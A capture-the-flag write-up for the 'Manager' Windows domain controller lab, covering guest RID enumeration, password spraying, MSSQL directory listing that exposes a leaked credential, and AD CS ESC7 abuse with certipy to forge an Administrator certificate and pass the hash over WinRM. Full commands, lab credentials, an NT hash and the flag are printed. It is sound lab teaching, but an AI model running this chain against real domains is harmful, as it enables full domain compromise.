# Manager Writeup

## Machine Information

| Machine | Manager |
|---|---|
| OS | Windows Server 2019 (Build 17763) |
| Difficulty | Easy |
| Target | 10.129.97.96 (`DC01.manager.htb`) |

> [!Note]
> This is a complete walkthrough of the machine, including the dead ends, wrong turns, and retries I hit along the way. enjoy... T-T

---

## Enumeration

### Nmap

I scanned the target and found a Windows Server 2019 Domain Controller for `manager.htb` with IIS, Kerberos, SMB, LDAP, **MSSQL on 1433**, WinRM on 5985, and AD CS (`manager-DC01-CA`). The clock was about 2 minutes off.

```
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
|_http-title: Manager
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: manager.htb)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap
1433/tcp  open  ms-sql-s      Microsoft SQL Server 2019 15.00.2000.00; RTM
3268/tcp  open  ldap
3269/tcp  open  ssl/ldap
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0
9389/tcp  open  mc-nmf        .NET Message Framing
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows
|_clock-skew: mean: -1m54s
| smb2-security-mode: 3.1.1: Message signing enabled and required
```

I set `dc=dc01.manager.htb`, `domain=manager.htb`, and `ca=manager-DC01-CA`, and added them to `/etc/hosts`. The web root served a "Content Writing Services" static site with no obvious inputs.

![Manager website](./images/website.png)

### User Enumeration via Guest

Using nxc to get RID information

```bash
nxc smb $ip -u 'guest' -p '' --rid > rid.txt
```

![RID enumeration output](./images/rid.png)

I filtered the RID output down to plain usernames.

```bash
grep '(SidTypeUser)' rid.txt | awk -F '\' '{print $2}' | cut -d ' ' -f1 > valid_user.txt
```

![Cleaned valid_user.txt](./images/valid_user.png)

`GetNPUsers.py -request` confirmed no account had `UF_DONT_REQUIRE_PREAUTH`, so AS-REP Roasting was out. A username-as-password spray over SMB initially failed with capitalized names, then succeeded once I lowercased them.(i forgor to screenshot brah)

```bash
nxc smb $ip -u valid_user.txt -p valid_user.txt --continue-on-success --no-bruteforce
# [+] manager.htb\operator:operator
```

## Initial Foothold

`operator` authenticated over SMB, LDAP, and MSSQL. `gpp_privileges` and `spider_plus` showed only the default SYSVOL policies, `enum_ca` confirmed AD CS (`http://10.129.97.96/certsrv/certfnsh.asp`), `MachineAccountQuota` was `0`, and BloodHound showed no direct path to Domain Admin only that `Raven` was in `Remote Management Users`.

![SYSVOL spider_plus metadata](./images/spider_plus.png)

I went back to the Nmap MSSQL port details, since port 1433 was the one service `operator` could reach.

![MSSQL port details from Nmap](./images/mssql_port.png)

`mssqlclient.py -windows-auth` logged in as `MANAGER\Operator` with `guest@master` rights. I used `xp_dirtree` to inspect `C:\inetpub\wwwroot\` and found a leftover archive `website-backup-27-07-23-old.zip`, which was also directly downloadable over HTTP.

```sql
xp_dirtree C:\inetpub\wwwroot\
```

![xp_dirtree revealing the website backup ZIP](./images/backup.png)

I downloaded the ZIP and listed its contents.

```bash
wget http://$ip/website-backup-27-07-23-old.zip
unzip -l website-backup-27-07-23-old.zip
```

![Archive listing showing .old-conf.xml](./images/old_conf.png)

Inside `.old-conf.xml`, the LDAP configuration stored plaintext credentials for `raven@manager.htb`, as in the snippet below.

```bash
cat .old-conf.xml
```
```xml
<access-user>
   <user>raven@manager.htb</user>
   <password>R4v3nBe5tD3veloP3r!123</password>
</access-user>
```

![Plaintext Raven credentials](./images/raven_creds.png)

Those credentials validated over WinRM as `manager.htb\raven` with `(Pwn3d!)`, giving me a full PowerShell session on the DC. BloodHound confirmed Raven's `Remote Management Users` membership.

![Raven in Remote Management Users](./images/raven_winrm.png)

---

## Privilege Escalation

### AD CS ESC7 `ManageCA` + Self-Appointed Officer

I confirmed the enrollment server with `nxc ldap -M adcs` as Raven.

```bash
nxc ldap $ip -u raven -p $pw -M adcs
# Found PKI Enrollment Server: dc01.manager.htb
# Found CN: manager-DC01-CA
```

![ADCS enrollment server via nxc](./images/adcs.png)

Running `certipy find -u raven@dc -p $pw -dc-ip $ip -target-ip $ip -vulnerable -stdout` flagged **ESC7** on `manager-DC01-CA`: Raven had **`ManageCa`** on the CA.

```text
[+] User ACL Principals : MANAGER.HTB\Raven
[!] Vulnerabilities
  ESC7 : User has dangerous permissions.
```

![ESC7 ManageCA for Raven](./images/ESC7.png)

I added Raven as a CA officer to obtain `ManageCertificates`, then dumped all templates with `certipy find ... -text` to find an enabled, powerful template. `SubCA` was enabled and had `Enrollee Supplies Subject`, `Any Purpose`, `Client Authentication`, and enrollment rights restricted to `Domain Admins` / `Enterprise Admins`.

![SubCA template properties](./images/SubCA.png)

```bash
certipy ca -ca $ca -add-officer raven -u raven@$dc -p $pw -target-ip $ip -dc-ip $ip
```

Then I requested a `SubCA` certificate with UPN `Administrator@manager.htb`. As expected, the enrollment was **denied** (`CERTSRV_E_TEMPLATE_DENIED`), but Certipy saved the private key `25.key` and returned Request ID 25. I issued that pending request as the officer, then retrieved it.

```bash
certipy req -u raven@$dc -p $pw -ca $ca -target-ip $ip \
  -template SubCA -upn Administrator@manager.htb -dc-ip $ip
# Request ID is 25, CERTSRV_E_TEMPLATE_DENIED, saving private key to '25.key'
```

The `CERTSRV_E_TEMPLATE_DENIED` is not a failure here,Raven is **not** allowed to enroll in `SubCA`, but her **officer** role lets her approve the denied request and download the certificate anyway.

![Denied SubCA request saving 25.key](./images/20_key.png)

I issued the pending request as the officer. if u encounter "Insufficient permissions to issue certificate" again just `repeat` -add-officer raven` and then issued request should be successfull.

```bash
certipy ca -u raven@$dc -p $pw -ca $ca -target-ip $ip -issue-request 25 -dc-ip $ip
# [*] Successfully issued certificate request ID 25
```

![Successfully issuing request 25](./images/issue_req.png)

Then I retrieved the certificate with the saved `25.key`.

```bash
certipy req -u raven@$dc -p $pw -ca $ca -target-ip $ip \
  -template SubCA -retrieve 25 -dc-ip $ip
# Got certificate with UPN 'Administrator@manager.htb', loaded '25.key'
# Saved to administrator.pfx
```

## Root

`certipy auth -pfx administrator.pfx -dc-ip $ip` performed PKINIT and returned the Administrator NT hash `ae5064c2f62317332c88629e025924ef`.

```bash
certipy auth -pfx administrator.pfx -dc-ip $ip
# [*] Got TGT
# [*] Got hash for 'administrator@manager.htb': ...:ae5064c2f62317332c88629e025924ef
```

![Administrator NT hash from PKINIT](./images/admin_hash.png)

I used that hash over WinRM to read `root.txt`.

```bash
evil-winrm-py -i $ip -u Administrator -H ae5064c2f62317332c88629e025924ef
type C:\Users\Administrator\Desktop\root.txt
# ad10678c61993d360879ae1e3985e05c
```

![Root flag captured](./images/root.png)

---

## Lessons Learned

- **Guest SMB + `--rid` is a reliable user source.** When `rpcclient enumdomusers` is denied, `nxc smb -u guest -p '' --rid` still gives every RID and username.
- **Case matters in password spraying.** My first username-as-password spray failed because the usernames were capitalized; lowercasing them immediately found `operator:operator`.
- **SQL Server guest access can expose the web root.** `xp_dirtree` listed `C:\inetpub\wwwroot\` and revealed a forgotten backup ZIP that was also served over HTTP.
- **Old config backups leak service credentials.** `.old-conf.xml` inside the ZIP had `raven`'s plaintext password, turning a guest SQL foothold into WinRM on the DC.
- **ESC7 works via the denied-request trick.** With `ManageCA` you can grant yourself `ManageCertificates` (`-add-officer`), request a `SubCA` certificate as Administrator (denied with `CERTSRV_E_TEMPLATE_DENIED` while saving the private key), then `-issue-request` and `-retrieve` to get a PKINIT-capable `administrator.pfx`.

---

## Tools & References

| Tool | Purpose |
|---|---|
| nmap | Port/service discovery, clock skew check |
| kerbrute | Kerberos username enumeration |
| nxc | SMB/LDAP auth, RID brute, GPO privileges, share spidering, ADCS discovery, MAQ |
| GetNPUsers.py | AS-REP Roasting check |
| bloodyad | BloodHound data collection |
| mssqlclient.py | SQL Server access and `xp_dirtree` enumeration |
| wget, unzip | Web backup download and extraction |
| evil-winrm-py | WinRM shell as Raven and Administrator |
| certipy | AD CS ESC7 discovery, officer addition, request/issue/retrieve, PKINIT auth |

**References:**
- [Certipy (ly4k)](https://github.com/ly4k/Certipy)
- [Certipy Wiki Privilege Escalation (ESC7)](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation)
- [Impacket mssqlclient.py](https://github.com/fortra/impacket/blob/master/examples/mssqlclient.py)
